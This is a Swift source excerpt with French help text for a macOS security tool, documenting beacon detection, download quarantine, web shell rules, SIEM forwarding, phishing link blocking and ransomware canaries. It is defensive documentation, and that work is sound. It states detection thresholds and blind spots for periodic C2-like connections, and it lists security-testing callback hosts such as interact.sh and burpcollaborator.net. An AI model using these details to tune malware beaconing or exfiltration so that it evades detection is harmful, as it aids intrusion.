                details: """
                • Outil : macOS ne propose pas d'API publique pour basculer l'alimentation du Bluetooth, donc RoamSwitch utilise l'outil open source Homebrew `blueutil` (`brew install blueutil`). S'il est absent, le menu affiche des instructions d'installation.
                • Rétablissement : le Bluetooth n'est réactivé sur un réseau fiable que s'il était activé juste avant que RoamSwitch ne le désactive ; un choix que vous avez fait vous-même en déplacement n'est pas annulé.
                • Désactivé par défaut : de nombreuses personnes utilisent des AirPods et similaires dans les cafés, donc couper silencieusement l'audio serait mal accueilli. Fonction optionnelle.
                • Si blueutil devient introuvable par la suite, la protection ne fait rien. Le menu affiche « blueutil est introuvable, elle est donc arrêtée » et une notification est envoyée.
                """,
                recommendation: "Si vous n'utilisez pas d'accessoires Bluetooth en déplacement, activez cette fonction pour éviter le balayage radio et les appairages non sollicités."
            ),
            LocalizedEntry(
                id: "feat_beacon_periodicity_watch",
                title: "Détection des connexions périodiques (Pro, désactivée par défaut)",
                summary: "Vous avertit lorsqu'un programme de ce Mac ouvre sans cesse de nouvelles connexions vers la même destination à intervalles presque réguliers. Les vérifications de mise à jour et les clients de synchronisation le font, tout comme un logiciel malveillant qui appelle son serveur à intervalle fixe : la notification indique donc seulement que les connexions sont périodiques et ne bloque rien. Réservée à Pro, désactivée par défaut.",
                details: """
                • Accès : élément de menu « Détection des connexions périodiques (Pro) ». Elle est désactivée par défaut, même avec Pro. Elle s'appuie sur l'extension réseau de RoamSwitch (celle de la protection des liens) : sans l'extension approuvée, elle ne fait rien (`get_guard_status` la montre désactivée, avec `system_extension_not_approved` ou `system_extension_not_active`).
                • Ce qui est jugé périodique : de nouvelles connexions TCP sortantes d'un programme vers une destination, avec au moins 12 intervalles, un intervalle moyen compris entre 20 secondes et 15 minutes et une dispersion (coefficient de variation) d'au plus 0,2. Elle dit seulement que les connexions sont périodiques et ne nomme jamais de cause, car les vérifications de mise à jour, les clients de synchronisation et les contrôles de santé sont périodiques aussi. Elle ne compte pas l'UDP (QUIC), ne voit pas un programme qui garde une seule connexion ouverte, et ne signale pas les intervalles irréguliers.
                • La notification : nomme le programme et la destination, l'intervalle moyen en secondes et le nombre de connexions à la suite, et donne le chemin du programme, sa signature (ID d'équipe, ou non signé), la dispersion, la durée en minutes et le programme qui l'a lancé. La même série est signalée une fois par jour au plus. Quand beaucoup de séries sont trouvées d'un coup, 5 sont annoncées une par une et les autres dans une notification groupée. Notification seule : rien n'est bloqué.
                • Non signalés d'emblée : les programmes ayant une signature valide de l'un de 30 développeurs connus (navigateurs, clients de synchronisation, messagerie, mises à jour, outils de développement, par exemple Google, Microsoft, Mozilla, Dropbox, Slack, Zoom, Tailscale, Docker, GitHub et Anthropic), les programmes de macOS dans les dossiers système et les programmes de RoamSwitch lui-même. Les ssh, scp et sftp d'Apple qui se connectent à intervalles à une adresse privée sur le port 22 ne sont gardés que dans l'historique des notifications. Les connexions vers la destination de transfert d'événements de RoamSwitch sont toujours signalées et ne peuvent pas être arrêtées, car une destination qui ne fonctionne pas doit se voir.
                • Arrêter des notifications : avec les boutons de la notification, ou en saisissant une entrée dans l'élément de menu « Notifications de connexions périodiques arrêtées… ». Il y a trois types d'entrée : un ID d'équipe de signature (tous les programmes de ce développeur ; la signature doit être valide), un chemin de programme (exactement ce chemin) et une destination (nom d'hôte ou adresse IP avec port facultatif, correspondance exacte). La notification propose un bouton pour la société, un bouton pour le programme et « Arrêter cette destination seule ».
                • Arrêter par destination : « Arrêter cette destination seule » arrête le couple formé par le programme de la notification et cette destination, donc seulement les connexions de ce programme vers cette destination. Quand un programme se connecte à beaucoup de destinations, comme une app qui exécute des machines virtuelles, il n'est plus nécessaire d'arrêter tout le programme. Pour un programme que la notification ne peut nommer ni par ID d'équipe ni par chemin (un shell, un interpréteur ou un outil réseau comme python ou curl, ou un programme inconnu), le bouton arrête cette destination pour tous les programmes.
                • La liste des notifications arrêtées affiche le nom du développeur sous la forme « Nom du développeur (ID d'équipe …) », ou « Nom du développeur inconnu (ID d'équipe …) » si aucun nom n'a été trouvé. Le nom est lu dans la signature lors de l'ajout, uniquement pour l'affichage, et ne sert jamais à la correspondance. Une entrée n'expire pas et reste jusqu'à ce que vous la repreniez ; la liste compte 64 entrées au plus, et les boutons des notifications peuvent servir 20 fois par jour. « Reprendre toutes les notifications arrêtées » dans la fenêtre vide la liste. Une notification arrêtée n'est ni envoyée ni inscrite dans l'historique des notifications.
                • MCP : l'entrée `beaconPeriodicityWatch` de `get_guard_status` contient `userExclusionCount` et `userExclusions` (kind, value, le programme associé, developerName, addedAt, source), en lecture seule. Rien ne peut être arrêté ni repris par MCP. `source` indique comment l'entrée a été ajoutée (bouton de la notification ou saisie manuelle) ; les entrées d'une version antérieure n'en ont pas.
                """,
                recommendation: "Quand une notification apparaît, vérifiez d'où vient le programme et quelle est la destination. Si vous le reconnaissez, arrêtez ses notifications avec les boutons de la notification. Sinon, examinez le chemin du programme, sa signature et le programme qui l'a lancé."
            ),
        ]
    }

    // MARK: - Features: malware & web protection

    private static func featuresFrMalware() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_webmail_download_guard",
                title: "Protection Web et E-mail (Analyse auto et mise en quarantaine des téléchargements) (Pro)",
                summary: "Surveille avec FSEvents les fichiers enregistrés depuis les navigateurs, Mail, Slack, Discord et similaires, les vérifie avec une signature statique et ClamAV, et déplace les menaces dans le coffre de quarantaine.",
                details: """
                • Dossiers surveillés : par défaut `~/Downloads`, `~/Desktop`, `~/Documents` ainsi que le dossier de téléchargement de Mail. Ajoutez ou retirez des dossiers avec « ⚙️ Gérer les dossiers surveillés… ».
                • Source du téléchargement : identifiée grâce à l'attribut étendu `com.apple.quarantine` que macOS y attache.
                • Vérification à deux niveaux : une vérification statique de signature sur l'appareil (lignes classiques de shell inversé et similaires ; fonctionne même sans ClamAV) plus une analyse ClamAV. Une correspondance de signature statique entraîne la mise en quarantaine quel que soit le verdict de ClamAV, et si ClamAV n'est pas d'accord, la notification indique qu'il pourrait s'agir d'un faux positif.
                • Quarantaine : les menaces sont déplacées vers `~/Library/Application Support/RoamSwitch/Quarantine/` (jamais supprimées). Si le déplacement échoue, la notification indique l'échec de la mise en quarantaine et vous demande de supprimer le fichier manuellement.
                • Fichier de test EICAR : la signature de test standard de l'industrie, inoffensive, n'est ni mise en quarantaine ni bloquée et ne déclenche aucune notification ; elle est simplement enregistrée dans l'historique des notifications (feat_notification_history).
                • Premier accès à un dossier : avant la demande d'autorisation de macOS, un avis unique explique qu'il s'agit d'une autorisation légitime pour cette fonction d'analyse.
                • Avertissements sur les modèles au format Pickle : voir feat_ai_model_guard.
                """,
                recommendation: "Installez et activez ClamAV, et ajoutez tout dossier de téléchargement de navigateur personnalisé aux dossiers surveillés."
            ),
            LocalizedEntry(
                id: "feat_web_rules",
                title: "Détection de web shells et de code web malveillant (PHP / JS / JSP / ASP / .htaccess) (Pro)",
                summary: "Détecte le code malveillant de la couche applicative web (web shells, injecteurs obfusqués, PHP déguisé en image, abus de .htaccess) avec un petit langage de règles sans expressions régulières. Les dossiers web de développement sont aussi analysés chaque jour et à la demande.",
                details: """
                • Origine des règles : trois niveaux : les règles intégrées au produit, un flux quotidien signé (en réception seule ; enregistré dans `~/Library/Application Support/RoamSwitch/web_rules.json`) et vos propres règles (`~/Library/Application Support/RoamSwitch/rules.d/*.json`). Vos fichiers de règles ne sont lus que s'ils vous appartiennent ou appartiennent à root et ne sont pas modifiables par le groupe ou les autres.
                • Vérifier ce que vous avez écrit : le schéma JSON d'un fichier de règles peut être écrit depuis les réglages avec « Exporter le schéma » (`~/Library/Application Support/RoamSwitch/web_rules.schema.json`). Indiquez-le à votre éditeur pour la complétion des clés et les alertes de faute de frappe. « Vérifier un fichier de règles… » indique, pour le fichier choisi, le nombre de règles utilisables, les fautes de frappe (une clé inconnue est accompagnée de la clé connue la plus proche) et les règles existantes qu'il remplacerait. Quand une règle personnelle remplace une règle intégrée ou du flux avec le même id, les réglages l'affichent comme une note, pas comme un avertissement.
                • Détection immédiate : appliquée, dans la même inspection statique, aux fichiers web enregistrés ou modifiés dans les dossiers surveillés par la Protection web et courrier (feat_webmail_download_guard). Contrairement à l'édition Linux, elle ne peut pas bloquer avant l'accès ; tout est détecté après coup (EndpointSecurity n'est pas utilisé).
                • Dossiers web de développement : `~/Sites`, `/Library/WebServer/Documents`, `~/Herd`, `~/Library/Application Support/Herd`, `/Applications/MAMP/htdocs`, `~/Library/Application Support/Local`, `~/Local Sites`, les dossiers de la vérification des CVE de paquets et les dossiers surveillés par la Protection web et courrier sont analysés une fois par jour et à la demande. L'analyse quotidienne n'entre ni dans `node_modules` (dépendances) ni dans `.git` (la détection immédiate dans les dossiers surveillés et une analyse manuelle d'un dossier choisi examinent `node_modules`). Les dossiers de test comme `tests` et `fixtures` ne sont pas soumis aux règles.
                • Dossiers de session PHP : la même analyse lit les fichiers `sess_...` des dossiers de session PHP (`session.save_path` dans le php.ini de Homebrew, MAMP et Herd ; à défaut, `/tmp`, `/private/var/tmp` et le dossier temporaire ; `tmp/php` de MAMP). Un dossier est listé, jamais parcouru, et les fichiers qui ne commencent pas par `sess_` ne sont pas ouverts. Un fichier de session qui mêle du code PHP à la valeur upload_progress est critical ; un fichier avec une balise d'ouverture PHP dans une valeur de session est high. Critical va dans le coffre de quarantaine ; high est seulement notifié.
                • Contrôle des domaines : « Contrôler les domaines » dans les réglages vérifie SPF, DMARC, MTA-STS et l'expiration de l'enregistrement des domaines saisis (20 au maximum) et affiche CAA et DNSSEC à titre d'information. Par défaut, rien n'est interrogé. Le contrôle ne s'exécute que lorsque vous saisissez des domaines et appuyez sur le bouton. Le `dig` de ce Mac interroge le résolveur pour les enregistrements TXT, CAA, DS et MX, et `curl` interroge le serveur RDAP du registre du TLD (après lecture de la liste publique de l'IANA, qui ne contient aucun nom de domaine) et, pour un domaine avec des enregistrements MX et TXT `_mta-sts`, l'hôte mta-sts du domaine lui-même. Le résultat s'affiche seulement à l'écran, rien n'est enregistré ni planifié.
                • Quarantaine : par défaut, seules les détections critical suivent le même parcours que les autres menaces (déplacement vers le coffre de quarantaine ; restauration ou suppression via « Gérer les fichiers en quarantaine »). Les détections high donnent seulement une notification, le hook et une liste dans les réglages ; le fichier n'est pas touché (vous pouvez aussi choisir « Mettre en quarantaine critical et high » ou « Ne pas mettre en quarantaine (notifier seulement) »). Medium et low sont signalées seulement et restent dans l'historique des notifications. Un fichier restauré avec « Exclure et restaurer » n'est plus détecté par les règles web (liste distincte des exclusions de ClamAV).
                • Hook après détection : placez un exécutable dans `~/Library/Application Support/RoamSwitch/hooks/post-detection` ; il s'exécute à chaque détection, avec du JSON sur l'entrée standard (condition : vous appartenir ou appartenir à root, non modifiable par le groupe ou les autres, de même pour le dossier parent ; arrêt au bout de 30 secondes).
                • Action sur le compte (désactivée par défaut) : une fois activée dans les réglages, pour une détection dont le fichier a été déplacé dans le coffre de quarantaine, le shell de connexion du propriétaire du fichier est désactivé (rien ne se passe si une détection high est laissée en place ou si la mise en quarantaine échoue). Un mot de passe administrateur est requis ; l'utilisateur connecté, root et les comptes d'UID inférieur à 501 ne sont pas touchés. Le shell d'origine est enregistré et peut être rétabli depuis les réglages.
                • Limites : un fichier est examiné en entier jusqu'à 64 Mo (un fichier plus gros sur ses 4 premiers et 4 derniers Mo, une image sur ses extrémités seulement) et, la recherche portant sur des suites de mots fixes, les chaînes découpées par construction de noms de variables, par exemple, ne sont pas suivies.
                """,
                recommendation: "Sur un Mac avec des dossiers web de développement : activez Pro et gardez les réglages par défaut. Un fichier que vous jugez être un faux positif peut être restauré depuis le coffre de quarantaine et ne sera plus détecté."
            ),
            LocalizedEntry(
                id: "feat_event_forwarding",
                title: "Transfert d'événements (SIEM, syslog, webhook) (Pro, désactivé par défaut)",
                summary: "Transfère les incidents et notifications enregistrés par RoamSwitch vers des destinations que vous saisissez vous-même (syslog, un fichier JSON Lines, un webhook signé). Désactivé par défaut : rien n'est envoyé.",
                details: """
                • Ce qui est envoyé : uniquement le nom d'hôte, l'ID d'événement, l'heure, le type, la gravité, la règle, l'action menée, l'ID et le nom du processus, et un résumé. Le contenu des fichiers, l'écran et la saisie ne sont jamais envoyés. RoamSwitch n'a aucune destination de son côté.
                • Destinations : syslog (`udp://`, `tcp://`, `tls://` ; RFC 5424 ou CEF ; TCP et TLS avec comptage d'octets ou saut de ligne), un fichier JSON Lines (0600, rotation par taille), un webhook signé (le curl fourni avec macOS ; l'adresse et la clé HMAC-SHA256 sont dans le trousseau et transmises à curl par l'entrée standard, pas en arguments).
                • TLS : la chaîne de certificats et le nom d'hôte sont vérifiés ; rien n'est envoyé s'ils ne peuvent pas l'être. Une AC privée peut être indiquée par un fichier PEM ; elle est alors la seule approuvée.
                • En cas d'échec : les événements TCP, TLS et webhook vont dans une file sur disque (0600, limitée en taille et en durée, conservée après redémarrage) et sont renvoyés à intervalles croissants. UDP et le fichier ne sont pas renvoyés. Les événements non envoyés à la fermeture de l'app restent dans la file pour les destinations qui renvoient.
                • Sécurité : les chaînes que peut choisir un attaquant (noms de processus, lignes de commande) sont échappées pour chaque format, et les caractères de contrôle comme les sauts de ligne deviennent `\\xNN` : impossible d'introduire un faux enregistrement.
                • Réglages : menu → Protection contre les logiciels malveillants → « Transfert d'événements (SIEM)… ». « Envoyer un test » vérifie les destinations avant d'enregistrer. Ne fonctionne que si une licence Pro est active.
                • Différence avec l'édition Linux : formats, réglages, renvois et classes d'adresses internes sont les mêmes. Les destinations par politique d'organisation (Fleet) de l'édition Linux n'existent pas sur Mac.
                • Adresses internes : tant que « Ne pas envoyer vers des adresses internes (bouclage, réseau local, lien local, métadonnées cloud) » est activé, rien n'est envoyé à une destination syslog ou webhook dont l'adresse est interne (CGNAT et adresses locales uniques comprises). Un nom d'hôte est résolu avant l'envoi, chaque adresse renvoyée est vérifiée, et seules les adresses vérifiées sont contactées. Pour envoyer à un SIEM du réseau local, ajoutez son adresse ou son CIDR dans « Destinations internes autorisées malgré tout ». Le réglage est activé par défaut pour une nouvelle configuration. Une configuration dont les destinations ont été enregistrées par une version antérieure est migrée une fois, au lancement de l'app ou quand les réglages du transfert sont relus : les adresses internes utilisées sont ajoutées à « Destinations internes autorisées malgré tout », le réglage est activé, et les adresses ajoutées sont notées dans l'historique des notifications (si cela s'est fait pendant que le transfert était désactivé, la note arrive au prochain démarrage du transfert). Une destination écrite sous forme d'adresse est migrée même transfert désactivé. Quand une destination est écrite sous forme de nom, le nom n'est résolu et migré qu'une fois que le transfert envoie (activé, avec Pro actif). Si un nom ne peut pas être résolu, le réglage reste désactivé, vous en êtes averti une fois, et un nouvel essai a lieu au prochain démarrage du transfert. Si vous le désactivez ensuite dans les réglages, il reste désactivé.
                • Mise en pause d'une destination : chaque attente avant un renvoi est légèrement décalée. Lorsqu'une destination TCP, TLS ou webhook échoue cinq fois de suite, l'envoi vers elle est suspendu 30 secondes, et la pause double tant que les échecs continuent (10 minutes au plus). Les événements de cette période vont dans la file de renvoi, et la fenêtre des réglages l'indique.
                """,
                recommendation: "Activez-le si vous avez un SIEM ou un serveur syslog et voulez conserver les incidents aussi hors de la machine. Pour un usage purement personnel, laissez-le désactivé."
            ),
            LocalizedEntry(
                id: "feat_ai_model_guard",
                title: "Avertissement lors du téléchargement d'un format de modèle d'IA dangereux (Pickle / PyTorch) (Pro)",
                summary: "Lorsqu'un fichier modèle `.pkl` / `.pickle` / `.pt` est téléchargé depuis Hugging Face, Civitai ou similaire, avertit que le format Pickle peut exécuter du code arbitraire lors du chargement, et recommande SafeTensors / GGUF.",
                details: """
                • Détection : vérifie l'extension des fichiers téléchargés dans les dossiers surveillés par la Protection Web et E-mail (feat_webmail_download_guard).
                • Risque : le Pickle de Python peut exécuter du code arbitraire pendant la désérialisation, donc le simple fait de charger un modèle malveillant peut compromettre le Mac.
                • Comportement : avertissement uniquement ; le fichier n'est pas mis en quarantaine (une correspondance de ClamAV ou de la signature statique entraîne toujours la mise en quarantaine comme d'habitude).
                """,
                recommendation: "Ne chargez pas de modèles Pickle / PyTorch provenant de sources inconnues ; utilisez plutôt des modèles `.safetensors` ou `.gguf`."
            ),
            LocalizedEntry(
                id: "feat_quarantine_manager",
                title: "Gestion des fichiers en quarantaine (coffre, restauration, suppression, exclusions d'analyse)",
                summary: "Les fichiers signalés par ClamAV ou la vérification de signature statique ne sont jamais supprimés ; ils sont conservés dans le coffre de quarantaine. Le gestionnaire de quarantaine permet de voir pourquoi, de restaurer à l'emplacement d'origine, de supprimer définitivement, ou d'exclure un chemin des analyses futures.",
                details: """
                • Ouvrir : « Protection contre les malwares (XProtect & ClamAV) » → « 📦 Gérer les fichiers en quarantaine… », ou « 📦 Ouvrir le gestionnaire de quarantaine… » sous Protection Web et E-mail.
                • Emplacement : `~/Library/Application Support/RoamSwitch/Quarantine/`, avec des métadonnées pour le chemin d'origine, le nom de la menace et l'heure de mise en quarantaine. Rien n'est supprimé sauf si vous choisissez explicitement Supprimer définitivement.
                • Restaurer : remet le fichier à son emplacement d'origine ; à utiliser uniquement lorsque vous êtes certain qu'il n'est pas infecté.
                • Exclure et restaurer : pour un faux positif confirmé, restaure le fichier et exclut ce chemin exact des analyses ClamAV futures. Les exclusions sont listées sous « Chemins exclus des analyses » dans la même fenêtre, où « Retirer l'exclusion » les annule.
                • Supprimer définitivement : supprime après confirmation. Cette action est irréversible.
                • L'outil MCP `get_quarantine_status` liste les fichiers en quarantaine.
                """,
                recommendation: "Supprimez les fichiers que vous ne reconnaissez pas, et n'utilisez « Exclure et restaurer » que pour des faux positifs certains, comme vos propres scripts ou binaires de développement."
            ),
            LocalizedEntry(
                id: "feat_xprotect_file_safety",
                title: "État de Apple XProtect & analyse de sécurité de fichier/app",
                summary: "Affiche la version des définitions et l'état de la protection intégrée de macOS contre les malwares, XProtect, et vérifie qu'un fichier ou une app quelconque est notarisé, signé par une autorité de confiance, avec un Team ID et l'attribut de quarantaine des téléchargements. Disponible dans l'édition gratuite.",
                details: """
                • Ouvrir : « Protection contre les malwares (XProtect & ClamAV) » → « Apple XProtect (Détection et correction de malware) » → « Vérifier l'état de XProtect… » / « Analyser la sécurité du fichier/de l'app… ».
                • Vérifications : approuvé par Apple (Notarisé/Gatekeeper) ou non, autorité de signature, Team ID, attribut de quarantaine des téléchargements Web (`com.apple.quarantine`), et le chemin.
                • Usage : avant d'ouvrir une app pour la première fois, confirmez qu'elle a été signée et notarisée par un développeur légitime.
                """,
                recommendation: "Analysez les apps d'origine inconnue avant de les lancer, et n'ouvrez rien qui ne soit ni approuvé ni signé."
            ),
            LocalizedEntry(
                id: "feat_dns_threat_guard",
                title: "Protection DNS contre les menaces (Bloquer malwares et C2) (Pro)",
                summary: "Applique un résolveur DNS sécurisé (Quad9, Cloudflare, AdGuard, CleanBrowsing) afin que les résolutions de noms vers des serveurs C2 de malwares et des sites d'hameçonnage soient bloquées dès l'étape DNS.",
                details: """
                • Fournisseurs : Quad9 (9.9.9.9 / 149.112.112.112), Cloudflare Security (1.1.1.2 / 1.0.0.2), AdGuard DNS (94.140.14.14 / 94.140.15.15, bloque aussi les publicités et traceurs), CleanBrowsing Security (185.228.168.9 / 185.228.169.9).
                • Politique : « Wi-Fi non fiable uniquement (Recommandé) » ou « Toujours actif sur tous les réseaux (y compris fiables) ».
                • Détails internes : l'assistant privilégié bascule les serveurs DNS du service réseau actif et rétablit les paramètres DHCP/DNS manuels d'origine lorsque vous revenez sur un réseau fiable.
                • État : le menu affiche « 🟢 DNS sécurisé actif » ou « 🏠 Réseau de confiance (DNS standard du routeur) ». Quand le DNS sécurisé n'est pas utilisé, la raison est indiquée (désactivé, fournisseur injoignable depuis ce réseau, DNS du VPN utilisé, trafic bloqué par le coupe-circuit, etc.). L'audit de sécurité Mac et la fenêtre d'état des protections affichent le même état.
                • Pendant la connexion à un VPN WireGuard : si son fichier de configuration définit `DNS`, le DNS du VPN est utilisé et non le DNS sécurisé. Le blocage des sites malveillants dépend du DNS du VPN. Le menu et la fenêtre d'état des protections affichent « DNS du VPN utilisé » ; aucune notification n'est envoyée. À la déconnexion, le DNS revient automatiquement à ce que prévoient vos réglages de la protection DNS contre les menaces. Avec une configuration sans `DNS` et avec Tailscale, le DNS sécurisé reste utilisé.
                """,
                recommendation: "Pour éviter le faux DNS sur le Wi-Fi public (détournement DNS) et les domaines malveillants, commencez avec Quad9 et la politique réservée au déplacement."
            ),
            LocalizedEntry(
                id: "feat_passive_link_guard",
                title: "Protection des liens (Détecter et bloquer les connexions d'hameçonnage : extension système, compatible DoH, le mode Avertissement échoue en mode fermé) (Pro)",
                summary: "Bloque sur l'appareil les connexions vers les sites d'hameçonnage et d'arnaque, pour tout navigateur ou toute app, en s'appuyant sur une liste de menaces de domaines d'arnaque connus et sur la détection d'usurpation de marque. Fonctionne comme une extension système de filtrage de contenu, avec un « sinkhole » /etc/hosts comme solution de repli jusqu'à ce que l'extension soit approuvée.",
                details: """
                • Modes : « Désactivé », « Demander d'abord (bloquer sans réponse) » et « Bloquer automatiquement les sites d'hameçonnage manifestes (recommandé) » (par défaut). Changez de mode sous Protection contre les malwares → « Protection des liens (détection des connexions d'hameçonnage) (Pro) ».
                • Ce qui est bloqué : uniquement les cas manifestes, c'est-à-dire les domaines figurant dans la liste de menaces ou une usurpation d'un nom de marque par des caractères, chiffres, symboles ou traits d'union ressemblants. Les astuces de marque insérée dans un sous-domaine, les TLD à haut risque et similaires sont traités comme des avertissements. Le moteur de verdict et la liste sont partagés avec l'édition Linux. Une usurpation de marque est jugée ainsi : les caractères, chiffres et symboles ressemblants sont ramenés à des lettres ASCII proches, les traits d'union et autres symboles sont retirés, puis le résultat est comparé au nom de la marque. Chaque étiquette de l'hôte est examinée, et un nom en punycode (xn--) est d'abord reconverti en Unicode. 51 marques sont protégées. Les noms placés sous le domaine propre d'une marque, et sous les domaines que seules des institutions peuvent enregistrer (.go.jp, .lg.jp, .ac.jp, .ed.jp, .gov, .edu, .mil, .gov.uk, .ac.uk), ne comptent pas comme usurpation de marque.
                • Extension système (recommandé) : l'extension système de filtrage de contenu `RoamSwitchLinkFilter` examine les flux TCP après la résolution de nom. Outre le nom d'hôte résolu par le système, elle lit aussi le SNI du ClientHello TLS, ce qui fonctionne même si le navigateur utilise son propre DoH / DoT. En mode blocage, elle abandonne le QUIC (UDP 443), où le SNI n'est pas visible, afin que les navigateurs se rabattent sur le TCP. La première utilisation nécessite une approbation dans les Réglages Système.
                • Empreinte JA3 : pour les connexions TLS dont le SNI a été lu, l'empreinte JA3 du client est également calculée. Les mises à jour de la liste de menaces ne contiennent pas de liste JA3, la décision repose donc uniquement sur le domaine.
                • Serveurs de rappel de test de sécurité : une connexion à des serveurs connus comme interact.sh, oast.*, burpcollaborator.net, oastify.com, dnslog.cn ou ceye.io déclenche seulement une notification. La connexion n'est jamais bloquée ni retenue, quel que soit le mode. Les outils de test de sécurité utilisent ces serveurs pour confirmer qu'une attaque a réussi.
                • Mode Avertissement (échoue en mode fermé) : la connexion correspondante est mise en pause et une notification Autoriser/Bloquer ainsi qu'un panneau au premier plan apparaissent ; le flux reprend ou est abandonné selon votre réponse. Sans réponse dans environ 8 secondes, la connexion est bloquée. Ce résultat n'est pas mis en cache, donc la tentative suivante redemandera. Les réponses que vous donnez réellement sont mémorisées. Le mode Avertissement nécessite l'extension système.
                • Solution de repli hosts : tant que l'extension n'est pas active, le mode blocage fait écrire les domaines par l'assistant privilégié sous forme de `0.0.0.0` dans une section gérée de `/etc/hosts`.
                • Liste de menaces : récupérée une fois par jour, en réception seule, sans envoi d'identifiants, et vérifiée avec une clé de liste Ed25519 dédiée (distincte de la clé de mise à jour de l'app). Désactiver la « Mise à jour auto » signifie zéro trafic sortant ; les données intégrées et la détection d'homographe continuent de fonctionner.
                • Sans Pro : le mode est enregistré mais rien n'est bloqué.
                • Si l’extension système attend l’approbation depuis 10 minutes, une notification est envoyée (au plus une fois tous les trois jours). Pendant l’attente, l’élément Protection des liens du menu reçoit 🟡 et « extension système en attente d’approbation », et linkGuard dans `get_guard_status` est partial (raison system_extension_not_approved). Pendant ce temps, seule la liste de /etc/hosts agit, et les connexions des navigateurs qui chiffrent le DNS (DoH) ne peuvent pas être arrêtées. Approuvez dans Réglages Système > Général > Éléments de connexion et extensions.
                """,
                recommendation: "Conservez le blocage automatique par défaut et approuvez l'extension système pour la protection la plus fiable. Si un outil interne est bloqué par erreur, utilisez « Autoriser une fois (5 min) » dans la notification."
            ),
            LocalizedEntry(
                id: "feat_link_safety_auditor",
                title: "Audit de sécurité des liens (Vérification manuelle, Zero Telemetry)",
                summary: "Avant d'ouvrir une URL suspecte, l'analyse entièrement sur l'appareil et évalue son risque sur une échelle de 100 en fonction des homographes Unicode, de l'usurpation de sous-domaine, des TLD à haut risque, du HTTP en clair, des adresses IP brutes, et plus encore. Disponible dans l'édition gratuite.",
                details: """
                • Ouvrir : Protection contre les malwares → « 🔗 Vérifier un lien manuellement… », ou l'outil MCP `audit_url_safety`.
                • Depuis MCP : l'outil `audit_url_safety` fait la même analyse, par défaut uniquement sur ce Mac. Avec « Laisser aussi les outils d'IA (MCP audit_url_safety) vérifier les cibles de redirection et le DNS d'une adresse e-mail » activé dans cette fenêtre (désactivé par défaut), il suit aussi les redirections, lit la date du certificat et interroge le DNS d'une adresse e-mail pour le lien transmis par une IA, jamais vers une adresse interne et 10 fois par minute au plus.
                • Adresses neutralisées : vous pouvez coller une adresse écrite comme dans les rapports de menaces, par exemple `hxxps://example[.]com`. Elle est ramenée à l'adresse d'origine avant l'analyse.
                • Homographes : détecte les caractères visuellement similaires comme les lettres cyrilliques ou grecques (Punycode / `xn--`).
                • Usurpation de sous-domaine : analyse des structures comme `apple.com.login-verify.xyz` qui intègrent le nom d'une grande marque.
                • TLD à haut risque : déduit des points pour les TLD courants dans l'hameçonnage jetable, comme `.xyz`, `.top`, `.tk`, `.icu`.
                • HTTP en clair et IP brutes : avertit du HTTP non chiffré sur les pages de connexion et des URL avec adresse IP nue.
                • Flux de menaces : si l'hôte (ou un domaine parent) figure dans le même flux de menaces que celui de la protection des liens, le lien est jugé dangereux et traité comme un lien que la protection bloquerait. La vérification lit seulement le fichier du flux déjà présent sur ce Mac ; rien n'est téléchargé.
                • Périmètre des communications : les URL ne sont jamais envoyées à une API d'analyse externe, de sorte que les URL confidentielles et les jetons n'arrivent ni chez le développeur ni chez un service d'analyse tiers. Uniquement lorsque vous vérifiez un lien manuellement, une requête HEAD est envoyée à l'URL saisie et aux cibles de ses redirections pour voir où mène le lien (le corps de la page n'est pas récupéré, aucun cookie ni Referer n'est envoyé). Une redirection vers une adresse de ce Mac ou du réseau interne (boucle locale, privée, métadonnées cloud) n'est pas suivie : le suivi s'arrête là et l'écran en indique la raison. Lorsque vous vérifiez une adresse e-mail, les enregistrements DNS MX, SPF et DMARC du domaine sont aussi interrogés.
                """,
                recommendation: "Ne cliquez pas directement sur les liens suspects reçus par e-mail ou chat ; vérifiez-les d'abord avec l'Audit de sécurité des liens."
            ),
            LocalizedEntry(
                id: "feat_ransomware_canary_guard",
                title: "Détection par fichiers leurres contre les rançongiciels & Air-Gap autonome avec gel de processus (Pro)",
                summary: "Place des fichiers leurres (canaris) cachés dans vos dossiers utilisateur. Dès que l'un d'eux est modifié, supprimé ou renommé, RoamSwitch coupe automatiquement le réseau, refuse les connexions entrantes de partage et met en pause (SIGSTOP) le processus suspect.",
                details: """
                • Fichiers leurres : quatre dans `~/Library/Application Support/RoamSwitch/CanaryGuard/`, plus des fichiers cachés commençant par `.roamswitch_security_canary_do_not_delete` dans Documents, Bureau, Téléchargements et Photos. Le SHA-256 de chaque fichier est enregistré comme référence.
                • Détection : surveillance kqueue en temps réel plus une vérification toutes les 60 secondes. Un délai de grâce de 10 secondes par fichier empêche le traitement en double d'une même rafale d'événements. Les fichiers réels modifiés dans les 60 dernières secondes sont enregistrés comme potentiellement affectés.
                • Réponse automatique : (1) verrouillage du pare-feu applicatif, (2) confinement Air-Gap (pf bloque tout le trafic et le Wi-Fi est désactivé, feat_airgap_containment), (3) refus des connexions entrantes au partage de fichiers (SMB) et au partage d'écran, (4) le processus suspect est mis en pause avec SIGSTOP plutôt que tué, (5) alerte urgente et fenêtre d'urgence au premier plan. La session à distance (SSH) reste active pendant l'isolement ; le blocage total de pf rejette les connexions venant d'autres machines.
                • Pourquoi geler plutôt que tuer : le réseau est déjà coupé, donc un processus en pause ne peut causer aucun dommage supplémentaire. En cas de faux positif, il est repris (SIGCONT) à la levée du confinement, sans perte de données.
                • Récupérer les fichiers : la fenêtre d'urgence affiche des liens vers No More Ransom et vers la page de la police nationale japonaise, qui réunissent des outils de déchiffrement gratuits, ainsi qu'un code QR du premier (le Mac ne peut pas l'ouvrir pendant l'isolement). Il n'existe d'outil que pour quelques familles dont le fonctionnement a été analysé, et RoamSwitch ne déchiffre pas lui-même les fichiers.
                • À la levée : le réseau et le Wi-Fi sont rétablis, le processus en pause est repris, et les fichiers leurres altérés sont régénérés.
